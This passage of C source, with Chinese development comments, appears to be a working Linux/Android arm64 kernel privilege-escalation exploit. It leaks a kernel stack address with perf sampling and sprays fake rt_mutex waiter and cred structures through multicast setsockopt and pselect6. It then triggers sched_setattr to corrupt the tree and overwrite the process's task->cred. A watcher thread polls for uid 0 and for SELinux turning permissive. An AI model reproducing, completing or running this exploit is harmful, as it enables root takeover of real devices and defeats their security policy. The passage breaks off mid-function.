                        (unsigned long long)(_bufa + 0xA0UL), (unsigned long long)_lk2); mark(_cbB); }
                }
                mark("land-probe tgt=dead0000 val=1a2b3c4d5e6f7788");
            } else if (getenv("G12_FAKE_CRED_LOW")) {
                uint64_t _fakec = _bufa;
                int _q;
                for (_q = 0x04; _q < 0x28; _q += 4) *(uint32_t *)(buf + _q) = 0;
                *(uint32_t *)(buf + 0xF0) = 1;                                    /* tss->osid */
                *(uint32_t *)(buf + 0xF4) = 1;                                    /* tss->sid = SECINITSID_KERNEL */
                *(uint64_t *)(buf + 0x78) = _bufa + 0xF0UL;                       /* cred->security */
                *(uint64_t *)(buf + 0x80) = _fakec;                               /* 写入值 */
                /* ★A641: 可覆盖写入值（comm 身份测试用）——写成可打印魔数 "IAMWRITE"
                 * 后，无论哪个 task 的 comm 被打中，ps/扫描都能直接看出来，比"非可打印"判据可靠。*/
                if (getenv("G12_WRITE_VAL"))
                    *(uint64_t *)(buf + 0x80) = (uint64_t)strtoull(getenv("G12_WRITE_VAL"), NULL, 0);
                /* ★A621: G12_TGT_REL 可把目标改成 task 上任意偏移（例如 comm=0x8B8）——
                 * 写入值 a _bufa 是指针字节，落地后 /proc/<pid>/comm 会从 "glfZ" 变成乱码，
                 * 以此判定"被写的 task 是否就是本进程"。 */
                *(uint64_t *)(buf + 0x90) = getenv("G12_TGT_REL")
                    ? ((uint64_t)g_task + (uint64_t)strtoull(getenv("G12_TGT_REL"), NULL, 0))
                    : ((uint64_t)g_task
                        + (getenv("G12_CRED_REAL") ? 0x7f0ULL : 0x7f8ULL));
                { char _cb9[144];
                  uint64_t _pt = getenv("G12_TGT_REL")
                      ? ((uint64_t)g_task + (uint64_t)strtoull(getenv("G12_TGT_REL"), NULL, 0))
                      : ((uint64_t)g_task + (getenv("G12_CRED_REAL") ? 0x7f0ULL : 0x7f8ULL));
                  snprintf(_cb9, sizeof _cb9, "fakecredlow cred=%llx val=%llx tgt=%llx gtask=%llx",
                    (unsigned long long)_fakec, (unsigned long long)_fakec,
                    (unsigned long long)_pt, (unsigned long long)g_task);
                  mark(_cb9); }
            }
            /* ★A634: 假 leftmost 独立成块（对任意分支都生效）。KP2087 证明：链能整条走完，
             * 最后死在 chain+0x828 的 wake_up_process(top_waiter->task)，fault=0x8c8(=task->pi_lock)
             * 而 task=NULL。top_waiter 就是 lock->waiters.rb_leftmost ⇒ 只要把 leftmost 指向页内假节点，
             * 并把 假节点+0x30(task) 设成 g_task、假节点+0x38(lock) 设成真锁，唤醒就有合法目标。*/
            if (getenv("G12_LM_FAKE2")) {
                uint64_t _fk = _bufa + 0xA0UL;
                *(uint64_t *)(buf + 0x40) = _fk;              /* lock->waiters.rb_leftmost */
                /* ★A645: KP2121 证明 erase 之后 chain 还会读 lock->waiters.rb_node(+34c)
                 * 并解引用 [rb_node+0x40]；树根若是垃圾（0xff…ff，fd_set 位图）就崩。
                 * ⇒ 把树根与假 leftmost 统一成同一个页内节点。fake+0x40 = buf+0xE0 仍在本页可读。*/
                /* ★A645b: 改为**树根置 0**。理由：chain+0x34c 读 lock->waiters.rb_node，
                 * +0x350 `cbz x13,+0x3d0` —— 树根为 0 时直接走安全出口，不再解引用 [x13+0x40]。
                 * （上一版把它指向假节点，等于让 chain 去读假节点的 prio，反而多一个要求。）*/
                *(uint64_t *)(buf + 0x38) = 0;                 /* lock->waiters.rb_node = 0 */
                *(uint64_t *)(buf + 0xA0) = _fk;              /* fake.pc 自指（黑、parent=self） */
                *(uint64_t *)(buf + 0xD8) = _bufa + 0x28UL;   /* fake+0x38 = fake.lock = 真锁 */
                *(uint64_t *)(buf + 0xD0) = (uint64_t)g_task; /* fake+0x30 = fake.task */
                /* ★A636: KP2090 证明收尾唤醒用的是 **waiter->task(buf+0xB0)**，不是假节点的 task：
                 * fault=0x8c8(=task->pi_lock) 且 task=NULL。直接给 waiter->task 也填真 task。*/
                *(uint64_t *)(buf + 0xB0) = (uint64_t)g_task; /* ★ waiter.task = g_task */
                { char _cbC[128]; snprintf(_cbC, sizeof _cbC, "lm-fake2b lmost=%llx ftask=%llx wtask=%llx lock=%llx",
                    (unsigned long long)_fk, (unsigned long long)g_task,
                    (unsigned long long)(uint64_t)g_task,
                    (unsigned long long)(_bufa + 0x28UL)); mark(_cbC); }
            }
        }
    }

    if (getenv("G12_STAMP_PATTERN")) {
        /* ★A575: 盖章落点标定 —— 264B 全填带索引哨兵 0x51AD0000+i。
         * 崩溃时 fault/pc 会暴露"哪个槽被当成指针"，一次运行即得 buf↔waiter 映射。
         * 43/46 要求 gsr_group.family@0x08 与 gsr_source.family@0x88 都是 AF_INET。 */
        int _i;
        for (_i = 0; _i < 264 / 8; _i++)
            *(uint64_t *)(buf + _i * 8) = 0x51AD0000ULL + (uint64_t)_i;
        *(uint32_t *)(buf + 0x00) = g_ifidx;          /* 保留 gsr_interface / gf_interface */
        *(uint16_t *)(buf + 0x08) = AF_INET;          /* gsr_group.ss_family */
        *(uint16_t *)(buf + 0x88) = AF_INET;          /* gsr_source.ss_family */
        if (getenv("G12_PAT_SRCDDR"))                 /* gsr_source 地址低 4 字节留在哨兵形态里便于识别 */
            *(uint16_t *)(buf + 0x8A) = 0;
        { char _pb[96]; snprintf(_pb, sizeof _pb, "pattern n=%d base=%llx", 264 / 8,
                                 (unsigned long long)(g_stack_base + 0x3c60UL)); mark(_pb); }
    }
    if (getenv("G12_FAM2")) {   /* A256: 在所有 payload 写入之后，强制把 gsr_source 的 family/src 写回合法值
                                 * ⇒ 用于判别 "-99/合法" 两种情况下拷贝是否落地；src 值由 G12_SRC32 指定 */
        *(uint16_t *)(buf + 0x88) = 0;   /* ★A436: 0x88=gf_fmode(MCAST_INCLUDE)，不能写 family */
        *(uint32_t *)(buf + 0x8c) = getenv("G12_SRC32")
            ? (uint32_t)strtoul(getenv("G12_SRC32"), NULL, 0) : 0xdeadbeefUL;
    }
    {
        struct sockaddr_in *_ga = (struct sockaddr_in *)(buf + 8);
        struct ip_mreqn _mr; int _jr;   /* ★A463: 用 ip_mreqn 带 ifindex，与 msfilter 的 gf_interface 保持一致 */
        if (_ga->sin_family != AF_INET || _ga->sin_addr.s_addr == 0)
            _ga->sin_addr.s_addr = htonl(0xEFFF0001UL);   /* 239.255.0.1 */
        memset(&_mr, 0, sizeof _mr);
        _mr.imr_multiaddr = _ga->sin_addr;
        _mr.imr_address.s_addr = htonl(0x00000000UL);        /* INADDR_ANY */
        _mr.imr_ifindex = (int)*(uint32_t *)(buf + 0x00);    /* 与 gf_interface 同一个 ifindex */
        errno = 0;
        _jr = setsockopt(g_sock, IPPROTO_IP, IP_ADD_MEMBERSHIP, &_mr, sizeof _mr);
        { char _b[80]; snprintf(_b, sizeof _b, "mjoin r=%d errno=%d grp=%08x",
                                _jr, errno, (unsigned)_ga->sin_addr.s_addr); mark(_b); }
        /* ★A574: msfilter/block_source 要求该组是 SSM 组（有 sources 数组），
         * 否则 ip_mc_msfilter 直接 -EADDRNOTAVAIL(99) —— 本轮 stamp-done ret=-99 即此。
         * 先做一次 IP_ADD_SOURCE_MEMBERSHIP 建出 sources。 */
        if (getenv("G12_SSM_JOIN")) {
            /* ★A574: 正确顺序（optname 数值见 uapi/linux/in.h）：
             *   42 MCAST_JOIN_GROUP / 46 MCAST_JOIN_SOURCE_GROUP / 48 MCAST_MSFILTER
             * ip_mc_msfilter 要求该组已有 pmc->sources，否则直接 -EADDRNOTAVAIL(99)。
             * 46 用 group_source_req{gsr_interface@0, gsr_group@8(128B), gsr_source@0x88(128B)}，
             * 必须用与 msfilter 相同的 interface index，否则落在不同 in_device 上。
             */
            /* ★A575: struct group_source_req 的 gsr_group 是 sockaddr_storage（8 字节对齐）
             * ⇒ 接口号后必须有 4 字节填充，group 在 +0x08、source 在 +0x88，总 260/264 字节。
             * 之前少这 4 字节填充 ⇒ family 落在 +0x04 ⇒ 内核 -EINVAL(22)。 */
            struct { uint32_t ifi; uint32_t pad; unsigned char grp[128]; unsigned char src[128]; } _greq;
            struct sockaddr_in *_g4, *_s4;
            memset(&_greq, 0, sizeof _greq);
            _greq.ifi = *(uint32_t *)(buf + 0x00);   /* 与 mjoin 用同一个 ifindex */
            _g4 = (struct sockaddr_in *)_greq.grp; _g4->sin_family = AF_INET;
            _g4->sin_addr.s_addr = _ga->sin_addr.s_addr;
            _s4 = (struct sockaddr_in *)_greq.src; _s4->sin_family = AF_INET;
            { const char *_ss = getenv("G12_SSM_SRC");
              _s4->sin_addr.s_addr = _ss && _ss[0] ? inet_addr(_ss) : inet_addr("192.168.31.142"); }
            errno = 0;
            { int _js = setsockopt(g_sock, IPPROTO_IP, 46 /*MCAST_JOIN_SOURCE_GROUP*/, &_greq, sizeof _greq);
              char _b2[96]; snprintf(_b2, sizeof _b2, "ssm-join r=%d errno=%d ifi=%u", _js, errno, *(uint32_t *)(buf + 0x00)); mark(_b2); }
        }
    }
    if (getenv("G12_PIN_CPU")) pin_cpu(1);   /* ★A583: 盖章线程独占 CPU1（此处仍是盖章之前的 syscall） */
    { int _on = MCAST_BLOCK_SOURCE;
      const char *_oe = getenv("G12_MCAST_OPT");
      if (_oe && _oe[0]) _on = (int)strtol(_oe, NULL, 0);
      if (getenv("G12_SKIP_SPRAY")) {   /* ★A477: 完全不喷涂 —— 用来判 CLEAN1 时序是否造出"干净悬垂" */
          mark("skip-spray");
          r = 0;
      } else
      { const char *_rp = getenv("G12_STAMP_REPEAT");
        long _n = (_rp && _rp[0]) ? strtol(_rp, NULL, 0) : 1;
        if (_n < 1) _n = 1;
        { uint64_t _ss; __asm__ __volatile__("mov %0, sp" : "=r"(_ss));
          if (g_ev) { g_ev[10] = (unsigned)_ss; g_ev[11] = (unsigned)(_ss >> 32); __sync_synchronize(); } }
        r = -1;
        for (long _i = 0; _i < _n; _i++)
            r = getenv("G12_SPRING")
                ? spring_setsockopt(g_sock, IPPROTO_IP, _on, buf, 264)   /* ★A313: 几何 0xa0 */
                : setsockopt(g_sock, IPPROTO_IP, _on, buf, 264);          /* 几何 0x80 */
      }
      /* ★2189b：原样保留语义，但**不打印**（printf = write = 覆盖刚涂的栈） */
      g_stamp_rr    = r;
      g_stamp_errno = errno;
    }
    /* ★A575: 两步盖章 —— MCAST 盖 buf+0x00..0x107（family@0x88 被迫为 2），
     * 随后 pselect(320) 把 bits = waiter-0x08 = buf+0x78 起的 0x50 字节覆盖面成我们要的值，
     * 正好把 0x88(rb_right) 改回 0，并写入 pc/rb_left/task/lock/prio/假协议。 */
    if (getenv("G12_HIJACK2")) {
        static unsigned char _hb[120];
        uint64_t _bufa2 = g_stack_base + 0x3c60UL;
        uint64_t _lk3   = _bufa2 + 0x28UL;        /* 假锁（MCAST 已置 0） */
        uint64_t _pr3   = _bufa2 + 0xC8UL;        /* 假 inet6_protocol */
        uint64_t _tg3   = 0xffffff800ac2df48ULL + 17ULL * 8ULL;
        size_t _sz3 = 40;                          /* nfds=320 ⇒ 40B/set */
        memset(_hb, 0, sizeof _hb);
        *(uint64_t *)(_hb + 0x08) = _pr3;          /* waiter.pc  = 写入值 */
        *(uint64_t *)(_hb + 0x10) = 0;             /* waiter.rb_right = 0 */
        *(uint64_t *)(_hb + 0x18) = _tg3;          /* waiter.rb_left  = 写目标 */
        *(uint64_t *)(_hb + 0x38) = (uint64_t)g_task;   /* waiter.task */
        *(uint64_t *)(_hb + 0x40) = _lk3;          /* waiter.lock = 假锁 */
        *(uint32_t *)(_hb + 0x48) = 110;           /* waiter.prio */
        *(uint64_t *)(_hb + 0x50) = 0xdead0000dead0000ULL;  /* handler = 毒 PC */
        *(uint64_t *)(_hb + 0x58) = 0;             /* err_handler */
        *(uint32_t *)(_hb + 0x60) = 0x0A;          /* INET6_PROTO_NOPOLICY|FINAL */
        if (getenv("G12_HIJACK3")) {
            /* ★A576: 先量 size（pselect 会把 res_in 位图写回用户 in 缓冲 ⇒ 变长字节数 = FDS_BYTES(n)），
             * 再按实测 size 把「内核镜像」整块写进 bits：bits+k 对应 waiter-0x08+k。
             * 这样不依赖任何 size 假设。 */
            static unsigned char img[1024];
            size_t _sz = 0, _k;
            uint64_t _bits = g_stack_base + 0x3cd8UL;       /* = waiter-0x08 */
            uint64_t _bufa4 = g_stack_base + 0x3c60UL;      /* 盖章基址 */
            uint64_t _lk4 = _bufa4 + 0x28UL;
            uint64_t _pr4 = _bufa4 + 0xC8UL;
            uint64_t _tg4 = 0xffffff800ac2df48ULL + 17ULL * 8ULL;
            memset(img, 0xAA, sizeof img);
            { struct timeval _tv; _tv.tv_sec = 0; _tv.tv_usec = 0;
              syscall(SYS_pselect6, 320, img, (void *)0, (void *)0, &_tv, (void *)0); }
            for (_k = 0; _k < 512; _k++) if (img[_k] != 0xAA) _sz = _k + 1;
            { char _b3[120]; snprintf(_b3, sizeof _b3, "measure size=%zu bits=%llx lk=%llx",
                _sz, (unsigned long long)_bits, (unsigned long long)_lk4); mark(_b3); }
            if (_sz >= 8 && _sz <= 300) {
                size_t _lim = _sz * 3;
                memset(img, 0, sizeof img);
                if (_lim > 0x08 + 8) *(uint64_t *)(img + 0x08) = _pr4;   /* waiter.pc */
                if (_lim > 0x10 + 8) *(uint64_t *)(img + 0x10) = 0;      /* rb_right = 0 */
                if (_lim > 0x18 + 8) *(uint64_t *)(img + 0x18) = _tg4;   /* rb_left = 目标 */
                if (getenv("G12_CREDHIJACK")) {   /* ★A577: 写 task->cred = 假 cred 地址 */
                    uint64_t _fake = g_stack_base + 0x3c60UL + 0xE0UL;
                    if (_lim > 0x18 + 8) *(uint64_t *)(img + 0x18) = (uint64_t)g_task + 0x7f8ULL;
                    if (_lim > 0x08 + 8) *(uint64_t *)(img + 0x08) = _fake;
                    { char _cb[128]; snprintf(_cb, sizeof _cb, "credhijack tgt=%llx val=%llx",
                        (unsigned long long)((uint64_t)g_task + 0x7f8ULL), (unsigned long long)_fake); mark(_cb); }
                }
                if (_lim > 0x38 + 8) *(uint64_t *)(img + 0x38) = (uint64_t)g_task;  /* task */
                if (_lim > 0x40 + 8) *(uint64_t *)(img + 0x40) = _lk4;   /* lock */
                if (_lim > 0x48 + 4) *(uint32_t *)(img + 0x48) = 110;    /* prio */
                { struct timeval _tv2; _tv2.tv_sec = 0; _tv2.tv_usec = 0;
                  long _r2 = syscall(SYS_pselect6, 320, img, img + _sz, img + 2 * _sz, &_tv2, (void *)0);
                  char _b4[128]; snprintf(_b4, sizeof _b4, "ps-fix3 r=%ld sz=%zu", _r2, _sz); mark(_b4); }
            }
        }
        if (getenv("G12_PROBE_SIZE")) {
            /* ★A576: 测 fd_set 的 size —— 三个候选布局各放一个未映射哨兵，
             * 谁被当成 waiter->lock 读出，fault 地址就说明真实 size。
             *   size=0x28: out 基址=bits+0x28 ⇒ waiter+0x38 = out+0x18 ⇒ 用户 _hb+0x40
             *   size=0x20: out 基址=bits+0x20 ⇒ waiter+0x38 = out+0x20 ⇒ 用户 _hb+0x48
             *   size=0x30: out 基址=bits+0x30 ⇒ waiter+0x38 = out+0x10 ⇒ 用户 _hb+0x38 */
            memset(_hb, 0, sizeof _hb);
            *(uint64_t *)(buf + 0xB8) = 0;          /* 清掉 MCAST 的 lk，只让修正写决定 */
            *(uint64_t *)(_hb + 0x40) = 0xdea00028ULL;
            *(uint64_t *)(_hb + 0x48) = 0xdea00020ULL;
            *(uint64_t *)(_hb + 0x38) = 0xdea00030ULL;
            mark("probe-size-armed");
        }
        { int _ok = 0;   /* ★A575: 先把 max_fds 撑到 ≥320，否则 core_sys_select 把 n 截断，尾部字段不会被拷贝 */
          if (getenv("G12_FIX_OPEN")) { int _oi; for (_oi = 0; _oi < 360; _oi++) if (open("/dev/null", O_RDONLY) >= 0) _ok++; }
          mark("ps-fix-open");
        }
        /* ★A679（round 1291）决定性修正：**最后一条盖章通道是 _hb**（pselect(320,_hb,...)），
         * 它把 waiter-0x08..waiter+0x70 整块覆盖 ⇒ 之前写到 buf+0x80/0x88/0x90 的
         * (MCAST 通道) 全部被盖掉。这正是"落地率只有 7~17%"的真正来源：
         * 不是 perf 随机，而是**两条盖章通道在竞争**（触发早于本行 ⇒ 用 buf 的值；晚于 ⇒ 用 _hb 的值）。
         * 修法：把 leaf-zero 三字段直接写进 _hb（+0x08=pc / +0x10=rb_right / +0x18=rb_left）。*/
        if (getenv("G12_LZ2_HB")) {
            uint64_t _pcv = (uint64_t)strtoull(getenv("G12_LZ2_PC") ? getenv("G12_LZ2_PC") : "0", NULL, 0);
            if (!_pcv) _pcv = g_my_cred ? ((uint64_t)g_my_cred - 4ULL) : 0xdead0000ULL;
            *(uint64_t *)(_hb + 0x08) = _pcv;   /* waiter.pc = cred-4（或探针毒值）*/
            *(uint64_t *)(_hb + 0x10) = 0;      /* waiter.rb_right = 0 */
            *(uint64_t *)(_hb + 0x18) = 0;      /* waiter.rb_left  = 0 ⇒ +0x168 leaf 分支 */
            { char _mb[128]; snprintf(_mb, sizeof _mb, "lz2-hb pc=%llx cred=%llx (leaf: *(pc+8)=0)",
                (unsigned long long)_pcv, (unsigned long long)g_my_cred); mark(_mb); }    if (getenv("G12_FILLPROBE_HB")) {   /* ★A681: _hb 通道逐槽唯一毒值（0xdead2000+8k）*/
                int _k2; for (_k2 = 0; _k2 < 15; _k2++)
                    *(uint64_t *)(_hb + 8 * _k2) = 0xdead2000ULL + (uint64_t)(8 * _k2);
                mark("fillprobe-hb 0xdead2000+8k @_hb+0");
            }
        }
        { struct timeval _tv; _tv.tv_sec = 0; _tv.tv_usec = 0;
          long _rp = syscall(SYS_pselect6, 320, _hb, _hb + _sz3, _hb + 2 * _sz3, &_tv, (void *)0);
          char _hb2[128]; snprintf(_hb2, sizeof _hb2, "ps-fix r=%ld lk=%llx pr=%llx tg=%llx",
              _rp, (unsigned long long)_lk3, (unsigned long long)_pr3, (unsigned long long)_tg3); mark(_hb2); }
    }
    g_stamp_ret = (r < 0) ? -errno : r;
    g_w_stamped = 1; __sync_synchronize();   /* ★A458: CLEAN1 也必须置位！否则 main 等 3 秒超时 → return 2
                                              *          → 进程退出 → __fput(udp) 卡 180s → 内核 panic */
    /* ★2189b：这里原本还有两条 printf + fflush，全部删除。
     * 从此函数返回后 W 只做用户态自旋，绝不进内核。 */
}

static volatile int g_w_spin_go, g_w_spin_done;
/* ★A580: 让**另一条线程**去跑 sched_setattr 触发链。
 * 动机：A579 实测链在写之后挂死，若由 main 触发，main 永远回不到用户态 ⇒ getuid 取证跑不到。
 * 由 trig 线程触发后，main 只需等一小会儿就能读自己的 cred（我们已把 main 的 task->cred 改成假 cred）。 */
static volatile int g_trig_go;
static volatile int g_verify_go;   /* ★A586: main 触发完成后通知 W 自己取证 */
static volatile int g_trig_ret = -777, g_trig_errno, g_trig_done;
static volatile unsigned *g_ev;   /* ★A594: mmap 证据通道（无 syscall 存 getuid 结果） */
/* ★A583: 官方缓解 —— 盖章线程与触发线程绑到不同 CPU，且盖章后只做用户态自旋 */

static void *trig_thread_fn(void *arg)
{
    struct { unsigned int size, policy; unsigned long long flags; int nice;
             unsigned int priority; unsigned long long rt, dl, period; } sa;
    (void)arg;
    if (getenv("G12_PIN_CPU")) pin_cpu(0);          /* 触发器放 CPU0 */
    while (!g_trig_go) __asm__ __volatile__("yield" ::: "memory");
    while (!g_w_stamped) __asm__ __volatile__("yield" ::: "memory");   /* 紧自旋，无 syscall */
    memset(&sa, 0, sizeof sa);
    sa.size = (unsigned int)sizeof sa; sa.policy = 3;
    sa.nice = getenv("G12_WALK_NICE") ? atoi(getenv("G12_WALK_NICE")) : 19;
    /* ★A580b: 只触发一次 —— 第一次 erase 已改写树，重复触发会读到被改过的树（KP1977 fault 在 +0x20） */
    g_trig_ret = (int)syscall(274, (int)g_tid_w, &sa, 0);
    g_trig_errno = errno;
    /* ★A594: sched_setattr 一返回就自证 uid —— 先存 mmap（无 syscall），再视情况落盘 */
    { int _uv = (int)syscall(SYS_getuid);
      if (g_ev) { g_ev[0] = 0x47530000u | ((unsigned)_uv & 0xffffu); g_ev[1] = 0x4f4b4f4bu; __sync_synchronize(); }
      if (_uv != 0) { char _bv[96]; snprintf(_bv, sizeof _bv, "trig-verify uid=%d (0=SUCCESS)", _uv); mark(_bv); } }
    /* ★A684: 把盖章返回值打出来 —— 判据：MCAST setsockopt 到底成没成功 */
    { char _bs[112]; snprintf(_bs, sizeof _bs, "srr ret=%d errno=%d rr=%d st=%d",
          g_stamp_ret, g_stamp_errno, g_stamp_rr, g_w_stamped); mark(_bs); }
    if (g_ev) { char _b2[176]; snprintf(_b2, sizeof _b2, "SP fut=%08x%08x op=%x ss=%08x%08x",
          (unsigned)g_ev[9], (unsigned)g_ev[8], (unsigned)g_ev[12],
          (unsigned)g_ev[11], (unsigned)g_ev[10]); mark(_b2); }
    g_trig_done = 1; __sync_synchronize();
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return 0;
}

/* W samples *itself* while looping a syscall, so the recorded sp values are
 * kernel-stack addresses of this thread.  The stack block is picked by
 * MAJORITY VOTE over (sp & ~0x3fff), not by the minimum: PERF_SAMPLE_REGS_INTR
 * hands out get_irq_regs(), and a perf hrtimer firing in softirq context can
 * surface a STALE pt_regs of another task - a kworker/idle stack in the lowest
 * vmalloc range (measured 0xffffff8008010000 on thyme, vs W's real stack deep
 * in the vmalloc area).  Those stragglers are rare, so the real stack wins the
 * vote; the min picked them and poisoned every leak-derived VA. */
static void leak_own_stack(void)
{
    /* ★A158: 设备实测可用的采样器（PERF_SAMPLE_REGS_INTR + arm64 SP/PC 位）
     * 旧实现 collect(mode=0) 在设备上拿不到样本（ok<16）⇒ g_stack_base 无效 */
    struct perf_event_attr pe; int fd, i, bestc = 0; unsigned long best = 0;
    unsigned long cand[32]; int cnt[32]; int nc = 0;
    size_t pg = 4096, dsz = pg * 64;
    struct perf_event_mmap_page *mp; unsigned char *data;
    uint64_t head, tail;
    memset(&pe, 0, sizeof pe);
    pe.type = PERF_TYPE_SOFTWARE; pe.size = sizeof pe;
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period = 500;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 31) | (1ULL << 32);   /* SP, PC */
    pe.disabled = 1; pe.exclude_kernel = 0; pe.wakeup_events = 1;   /* ★A349: 只采内核态 ⇒ sp 一定是内核栈 */
    fd = (int)syscall(SYS_perf_event_open, &pe, (pid_t)tid_of(), -1, -1, 0);   /* ★A301: 只采 W 自己（pid=0 会混入 main 的栈）*/
    if (fd < 0) { printf("[!] perf_event_open errno=%d\n", errno); return; }
    mp = mmap(NULL, dsz + pg, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (mp == MAP_FAILED) { printf("[!] perf mmap errno=%d\n", errno); close(fd); return; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    { int _ni = getenv("G12_LEAK_N") ? atoi(getenv("G12_LEAK_N")) : 12000;
      for (i = 0; i < _ni; i++) syscall(SYS_getpid); }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    head = mp->data_head; tail = mp->data_tail; data = (unsigned char *)mp + pg;
    while (tail < head) {
        struct perf_event_header *h = (void *)(data + (tail & (dsz - 1)));
        if (h->size < 8 || h->size > 4096) break;
        if (h->type == PERF_RECORD_SAMPLE) {
            unsigned char *q = (unsigned char *)h + sizeof(*h);
            uint64_t ip = *(uint64_t *)q; q += 8 + 8;
            uint64_t sp = *(uint64_t *)q;
            /* ★A353: 原过滤 (x>>40)==0xffffff 同时放过线性映射(0xffffffc0…)与 vmalloc(0xffffff80…)；
             * 内核栈在 vmalloc ⇒ 必须 (sp>>32)==0xffffff80 才是栈，否则票数会被 task_struct 之类污染 */
            if ((ip >> 40) == 0xffffffULL && (sp >> 32) == 0xffffff80ULL) {
                unsigned long b = sp & ~0x3fffUL; int k;
                for (k = 0; k < nc; k++) if (cand[k] == b) break;
                if (k == nc) { if (nc < 32) { cand[nc] = b; cnt[nc] = 0; nc++; } else { tail += h->size; continue; } }
                if (++cnt[k] > bestc) { bestc = cnt[k]; best = b; }
            }
        }
        tail += h->size;
    }
    mp->data_tail = tail;
    close(fd);
    { int _minv = getenv("G12_LEAK_MIN") ? atoi(getenv("G12_LEAK_MIN")) : 8;
      if (!best || bestc < _minv) { printf("[!] W stack leak failed (best=%#lx votes=%d min=%d)\n", best, bestc, _minv); return; } }
    /* ★A446: 内核栈 16KB 对齐校验（实测 sb=0xffffff8037d2800 这种非对齐值会让喷涂整体错位） */
    if (best & 0x3fffUL) {
        mark("stack-misaligned");
        printf("[!] W stack leak not 16K aligned: %#lx\n", (unsigned long)best);
        if (getenv("G12_ALLOW_MISALIGN")) { /* 允许继续（调试用） */ }
        else { best &= ~0x3fffUL; }
    }
    g_stack_base = best; g_e_est = best + 0x3c38;
    /* ★A531: 强制指定栈基 —— 用于"用 KP 的 X25 反推 sb"后的复跑（两侧闭环），
     * 也用于验证 perf 泄漏的 sb 是否真的映射（lk=该基址+0x10，trylock 若不 fault 即映射）。 */
    if (getenv("G12_SB_ABS")) {
        uint64_t _sb = (uint64_t)strtoull(getenv("G12_SB_ABS"), NULL, 0);
        if (_sb && !(_sb & 0x3fffULL)) { g_stack_base = _sb; g_e_est = _sb + 0x3c38;
            { char _m[96]; snprintf(_m, sizeof _m, "sb-abs forced=%llx", (unsigned long long)_sb); mark(_m); } }
        else mark("sb-abs rejected(not 16K aligned)");
    }
    printf("[+] W stack: base=%#lx votes=%d waiter=%#lx\n", best, bestc, g_e_est);
    fflush(stdout);
    {   /* ★A360: 把前 3 名候选与票数落盘（fsync），排查"泄漏选错栈" */
        int _df = open("/sdcard/gl_leak.txt", O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (_df >= 0) {
            char _db[256]; int _dl = 0, _i4, _j4;
            _dl += snprintf(_db + _dl, sizeof _db - _dl, "chosen=%llx votes=%d nc=%d\n",
                            (unsigned long long)best, bestc, nc);
            for (_j4 = 0; _j4 < 3 && _j4 < nc; _j4++) {
                int _bi = -1;
                for (_i4 = 0; _i4 < nc; _i4++) {
                    int _used = 0, _t5;
                    for (_t5 = 0; _t5 < _j4; _t5++) if (cand[_t5] == cand[_i4]) _used = 1;
                    if (_used) continue;
                    if (_bi < 0 || cnt[_i4] > cnt[_bi]) _bi = _i4;
                }
                if (_bi < 0) break;
                _dl += snprintf(_db + _dl, sizeof _db - _dl, "  #%d %llx x%d\n",
                                _j4, (unsigned long long)cand[_bi], cnt[_bi]);
                /* 交换到前面，避免重复统计 */
                { unsigned long _tc = cand[_j4]; cand[_j4] = cand[_bi]; cand[_bi] = _tc;
                  int _tn = cnt[_j4]; cnt[_j4] = cnt[_bi]; cnt[_bi] = _tn; }
            }
            write(_df, _db, (size_t)_dl); fsync(_df); close(_df);
        }
    }
}

/* ★A330: 栈泄漏交叉校验 —— 连续两次独立采样必须给出同一 base，否则重试（最多 10 轮） */
static void leak_own_stack_verify(void)   /* ★A450: 多轮采样 + 只收 16KB 对齐 + 众数（≥2 次）确认 */
{
    uint64_t cand[8]; int cnt[8]; int nc = 0, t, k;
    uint64_t best = 0; int bestc = 0;
    for (t = 0; t < 8; t++) {
        g_stack_base = 0;
        leak_own_stack();
        {
            uint64_t v = g_stack_base;
            if (!v) continue;
            if (v & 0x3fffUL) continue;                 /* 非对齐样本直接丢 */
            for (k = 0; k < nc; k++) if (cand[k] == v) break;
            if (k == nc) { if (nc >= 8) continue; cand[nc] = v; cnt[nc] = 0; nc++; }
            cnt[k]++;
            if (cnt[k] > bestc) { bestc = cnt[k]; best = v; }
            if (bestc >= 2) break;                      /* 两次独立一致 ⇒ 采用 */
        }
    }
    if (bestc >= 2) {
        g_stack_base = best;
        printf("[+] stack leak confirmed %#lx x%d\n", (unsigned long)best, bestc);
        mark("stack-confirmed");
    } else {
        g_stack_base = 0;
        printf("[!] stack leak unreliable (best=%#lx x%d nc=%d)\n", (unsigned long)best, bestc, nc);
        mark("stack-unreliable");
    }
    fflush(stdout);
}

/* ★A675: uid 看门狗 —— 在触发**之前**就开始自旋 getuid，
 * 一旦看到 uid==0（说明 cred->uid 被写成 0），立刻 mark（mark 内部 fsync）+ 冻结，
 * 抢在 enqueue 的 panic 之前把判据落盘。*/
static void *uid_watch_thr(void *a)
{
    (void)a;
    for (;;) {
        if (getenv("G12_WATCH_SEL")) {   /* ★A695: 轮询 /sys/fs/selinux/enforce，见 '0' 即落盘 */
            int _sf2 = open("/sys/fs/selinux/enforce", O_RDONLY);
            if (_sf2 >= 0) { char _cb2; if (read(_sf2, &_cb2, 1) == 1 && _cb2 == '0') mark("WATCH-SEL Permissive"); close(_sf2); }
        }
        int u = (int)syscall(SYS_getuid);
        if (u != 2000 && u != 0) {          /* ★A693: 可识别毒值也能被看到 */
            char _wu[96]; snprintf(_wu, sizeof _wu, "WATCH-UIDMAGIC uid=%d", u); mark(_wu);
        }
        if (u == 0) {
            mark("WATCH-UID0 getuid()==0 SUCCESS");
            for (;;) __asm__ __volatile__("yield" ::: "memory");
        }
    }
    return 0;
}

static void *w_thr(void *a)
{
    /* the stage's own fset: a later stage reassigns g_fs, and this W must keep
     * cleaning its own stage's words */
    struct fset *fs = g_fs;
    int r;
    (void)a;
    g_tid_w = tid_of();
    /* ★A536: 栈基外部注入（用于 QEMU 台架：guest 里 perf leak 不可用）。
     * 放在 w_thr 最前面，保证与 leak 成功与否无关；设置后跳过 leak。 */
    if (getenv("G12_SB_ABS")) {
        uint64_t _sb0 = (uint64_t)strtoull(getenv("G12_SB_ABS"), NULL, 0);
        if (_sb0 && !(_sb0 & 0x3fffULL)) {
